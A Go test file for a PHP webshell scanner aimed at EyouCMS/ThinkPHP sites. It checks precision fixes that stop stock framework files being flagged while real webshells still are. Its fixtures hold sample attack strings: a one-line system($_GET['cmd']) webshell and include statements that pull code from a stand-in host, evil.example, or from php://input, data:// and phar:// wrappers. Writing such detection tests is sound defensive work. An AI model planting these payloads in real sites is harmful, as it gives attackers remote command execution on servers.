// eyoucms_test.go — white-box precision tests for the shared lexical webshell
// heuristics in eyoucms.go (suspiciousPHPHead and its boundary-aware helpers).
// EyouCMS ships the ThinkPHP framework verbatim; its headers carry http://thinkphp.cn
// URLs and its loaders are full of include/require, so the pre-fix rule-6 over-match
// and the "system(" ⊂ "filesystem(" substring hazard flagged stock framework files
// as CRITICAL. These tests lock both fixes without changing production behavior on
// genuinely malicious input.
package eyoucms

import (
	"path/filepath"
	"strings"
	"testing"
)

// TestSuspiciousPHPHead_Rule6Precision locks the fix for the rule-6 over-match: a
// remote/stream wrapper only counts when it is the actual include/require target,
// so clean ThinkPHP code (a header-docblock thinkphp.cn URL beside a local require,
// or the word "required") is left alone, while a genuine remote/stream include
// still fires.
func TestSuspiciousPHPHead_Rule6Precision(t *testing.T) {
	clean := []string{
		// Stock ThinkPHP loader header: copyright URL then a LOCAL require.
		"<?php\n// | Copyright (c) 2006~2019 http://thinkphp.cn All rights reserved.\n" +
			"require __DIR__ . '/../../base.php';\n",
		// A namespaced include of a local class map, with a doc URL above it.
		"<?php\n/** @see https://www.eyoucms.com/plugins/ */\n" +
			"include $this->getConfigPath() . 'tags.php';\n",
		// The word "required" in a validation message beside a bare URL must not match.
		"<?php\n// docs: https://www.kancloud.cn/manual/thinkphp5\n$msg = '该字段 required';\n",
	}
	for i, src := range clean {
		if ok, reason := suspiciousPHPHead(src); ok {
			t.Errorf("clean[%d] wrongly flagged as %q:\n%s", i, reason, src)
		}
	}

	malicious := []string{
		"<?php include('http://evil.example/x.php');",
		"<?php include_once(\"php://input\");",
		"<?php require $base . 'data://text/plain;base64,PD9waHA=';",
		"<?php @include \"phar://cache/x.phar/y.php\";",
	}
	for i, src := range malicious {
		if ok, _ := suspiciousPHPHead(src); !ok {
			t.Errorf("malicious[%d] should still fire: %q", i, src)
		}
	}
}

// TestSuspiciousPHPHead_Rule4FilesystemFP locks the boundary fix for codeSinks: a
// ThinkPHP helper named ...filesystem() reading $_POST must not be read as a
// request-into-sink webshell just because "system(" is a substring of "filesystem(",
// while a real $_GET -> system() webshell still fires.
func TestSuspiciousPHPHead_Rule4FilesystemFP(t *testing.T) {
	core := "<?php\nfunction think_filesystem($cfg) {\n  return $_POST['disk'];\n}\n"
	if ok, reason := suspiciousPHPHead(core); ok {
		t.Errorf("think_filesystem()+$_POST wrongly flagged as %q", reason)
	}
	shell := "<?php system($_GET['cmd']);"
	if ok, _ := suspiciousPHPHead(shell); !ok {
		t.Error("a genuine $_GET -> system() webshell must still fire")
	}
}

// TestContainsCallAny_Boundary pins the identifier-boundary contract directly: a
// sink is matched only as a whole call name, never as the tail of a longer
// identifier.
func TestContainsCallAny_Boundary(t *testing.T) {
	if containsCallAny("think_filesystem($_post['x'])", codeSinks) {
		t.Error("think_filesystem( must not match the system( sink")
	}
	if containsCallAny("$x = data_retrieval($y);", codeSinks) {
		t.Error("retrieval( must not match the eval( sink")
	}
	if !containsCallAny("system($_get['cmd']);", codeSinks) {
		t.Error("a genuine system( call must match")
	}
	if !containsCallAny("eval($p)", codeSinks) {
		t.Error("eval( at string start must match")
	}
}

// TestCheckCore_CleanFrameworkNotFlagged is the end-to-end lock on the real emit
// path (checkCore -> suspiciousPHPHead) for the known-clean core tree
// core/library/think: an unmodified loader (thinkphp.cn header URL + local require)
// and a think_filesystem()+$_POST helper must produce ZERO ey_core_injection
// findings, while a genuinely malicious remote-include core file is still flagged.
func TestCheckCore_CleanFrameworkNotFlagged(t *testing.T) {
	dir := t.TempDir()
	base := filepath.Join(dir, "core", "library", "think")

	loader := filepath.Join(base, "Loader.php")
	fsCore := filepath.Join(base, "Filesystem.php")
	evil := filepath.Join(base, "Evil.php")

	coreWriteFile(t, loader,
		"<?php\n// | Copyright (c) 2006~2019 http://thinkphp.cn All rights reserved.\n"+
			"require __DIR__ . '/../../base.php';\n")
	coreWriteFile(t, fsCore,
		"<?php\nfunction think_filesystem($cfg) { return $_POST['disk']; }\n")
	coreWriteFile(t, evil,
		"<?php\ninclude('http://evil.example/x.php');\n")

	findings := checkCore(Site{Root: dir})

	if got := coreCountID(findings, "ey_core_injection"); got != 1 {
		t.Fatalf("want exactly 1 ey_core_injection (only the remote include), got %d (findings=%+v)", got, findings)
	}
	for _, f := range findings {
		if f.ID != "ey_core_injection" {
			continue
		}
		if !strings.HasSuffix(f.Target, "Evil.php") {
			t.Fatalf("the flagged core file must be Evil.php, got %s", f.Target)
		}
	}
}
